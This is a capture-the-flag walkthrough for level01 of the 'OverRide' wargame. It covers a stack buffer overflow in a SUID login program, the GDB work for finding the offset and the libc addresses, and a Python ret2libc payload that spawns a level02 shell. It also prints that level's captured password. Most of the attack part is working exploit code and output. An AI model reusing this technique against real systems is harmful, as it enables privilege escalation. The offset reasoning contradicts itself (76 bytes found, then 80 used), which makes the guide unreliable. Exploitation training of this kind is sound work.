# Project Global instructions
## log with SSH on localhost or IP shown on network (routed to 4242 in QEMU)
```bash
ssh level01@127.0.0.1 -p 42420
```

> Once logged-in, you will have to find a way to read the ".pass" file with the "level0X" user account of the next level (X = number of next level).
This ".pass" file is located at the home root of each (level00 exclu) user.

***********************************

## LOGIN
Login: level01
password : uSq2ehEGT6c9S24zbshexZQBXUGrncxn5sD5QfGL

## Check the home directory and permissions
```bash
level01@OverRide:~$ ls -l
total 8
-rwsr-s---+ 1 level02 users 7340 Sep 10  2016 level01
```

> We have an executable file level01 with the SUID bit set, owned by level02.

Try to run the executable
```bash
level01@OverRide:~$ ./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: test
verifying username....

nope, incorrect username...

level01@OverRide:~$ ./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password: test_password
nope, incorrect password...
```

The program asks for a username and then a password.
Check the file type
```bash
scp -P 42420 level01@127.0.0.1:level01 .
```

> Analyze the file in Ghidra (or review the provided source.c).
> Check the decompiled code (or provided source)
Key findings from the C code (refer to level01/source.c for full code):
```bash
// Global variable for username
char a_user_name[256]; // Or similar size based on fgets usage

int verify_user_name(void) {
  puts("verifying username....\n");
  return memcmp(a_user_name, "dat_wil", 7u); // Compares input username with "dat_wil"
}

int verify_user_pass(char *password_input) {
  return memcmp(password_input, "admin", 5u); // Compares input password with "admin"
}

int main(void) {
  char password_buffer[64]; // Buffer for password input, size 64
  // ...
  printf("Enter Username: ");
  fgets(a_user_name, 256, stdin); // Reads username into a_user_name
  // ... (remove newline from a_user_name) ...
  if (verify_user_name() != 0) {
    puts("nope, incorrect username...\n");
  } else {
    puts("Enter Password: ");
    fgets(password_buffer, 100, stdin); // Reads up to 99 chars into password_buffer (64 bytes) -> BUFFER OVERFLOW
    verify_user_pass(password_buffer);  // Checks password (expects "admin")
    puts("nope, incorrect password...\n"); // ALWAYS prints this, even if password is correct
  }
  return 1;
}
```

The verify_user_name function expects the username "dat_wil".
The verify_user_pass function expects the password "admin".
Crucially, fgets(password_buffer, 100, stdin) attempts to read up to 99 characters into password_buffer which is only 64 bytes large. This is a stack-based buffer overflow vulnerability.
Even if both username and password are correct, the program prints "nope, incorrect password..." and exits. This means we must exploit the overflow, not just provide correct credentials.
checksec output (shown when logging into level01) indicates "NX disabled", meaning the stack is executable. However, Ret2Libc is a more robust technique.

## Exploit Plan: Stack Buffer Overflow + Ret2Libc
Provide "dat_wil" as the username.
For the password, craft a payload to overflow password_buffer (64 bytes).
Overwrite the saved EBP and the return address (EIP) on the stack.
Make EIP point to the system() function in libc.
Set up the stack so system() receives "/bin/sh" as its argument.

## 1. Find the Offset to EIP
We need to determine how many bytes to send to overwrite EIP.

password_buffer size: 64 bytes.
Saved EBP: 4 bytes.
We'll use GDB with a pattern to find the exact offset.

```bash
level01@OverRide:~$ gdb -q ./level01
Reading symbols from ./level01...(no debugging symbols found)...done.
(gdb) pattern_create 100 # Assuming GDB PEDA extension
# Copy the generated pattern
(gdb) r
Starting program: /home/users/level01/level01
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password: Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2A
nope, incorrect password...

Program received signal SIGSEGV, Segmentation fault.
0x37634136 in ?? ()
(gdb) pattern_offset 0x37634136
# Output will be: 0x37634136 found at offset 76
# If the above states offset 76, it means 76 bytes fill up to *just before* EIP is written.
# This means 64 (buffer) + 12 (padding) + 4 (saved EBP) = 80 bytes to reach EIP.
```

## 2. Find Addresses (within GDB on the target machine)
```bash
(gdb) r # Run with any input to load libc
# ... (program might crash or ask for input) ...
(gdb) p system
$1 = {<text variable, no debug info>} 0xf7e6aed0 <system> # Example, will vary
(gdb) p exit
$2 = {<text variable, no debug info>} 0xf7e5eb70 <exit>   # Example, will vary
(gdb) info proc map
# Find the memory range for /lib32/libc-2.15.so (or similar)
# Example: 0xf7e2c000 0xf7fcc000 ... /lib32/libc-2.15.so
(gdb) find 0xf7e2c000, 0xf7fcc000, "/bin/sh"
# Example output: 0xf7f897ec
# Verify:
(gdb) x/s 0xf7f897ec
0xf7f897ec:	 "/bin/sh"
```

Qdresses found (could vary):
system_addr = 0xf7e6aed0
exit_addr = 0xf7e5eb70
bin_sh_addr = 0xf7f897ec

## 3. Craft the Payload
The payload structure for Ret2Libc system("/bin/sh"):
    JUNK_BYTES (80) + system_addr_little_endian + exit_addr_little_endian + bin_sh_addr_little_endian

Python code to generate this:
```bash
import struct

def p32(addr):
  return struct.pack("<I", addr)

offset = 80
system_addr = 0xf7e6aed0  # From GDB
exit_addr = 0xf7e5eb70    # From GDB
bin_sh_addr = 0xf7f897ec  # From GDB

payload = b"dat_wil\n"    # Username
payload += b"A" * offset
payload += p32(system_addr)
payload += p32(exit_addr)   # Return address for system()
payload += p32(bin_sh_addr) # Argument for system()

# Print to stdout for piping
import sys
sys.stdout.buffer.write(payload)
```

Save this as exploit.py.

## Exploit
```bash
level01@OverRide:~$ (python exploit.py; cat) | ./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: verifying username....

Enter Password:
nope, incorrect password...

$ whoami
level02
$
```

> We now have a shell with level02 privileges.

## Get the flag in level02 home directory
```bash
$ pwd
/home/users/level01
$ cd ../level02
$ cat .pass
97156275085274347728030029028999
$
```

## Access level02
```bash
level01@OverRide:~$ su level02
Password: 97156275085274347728030029028999
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
No RELRO        No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   /home/users/level02/level02
level02@OverRide:~$
```
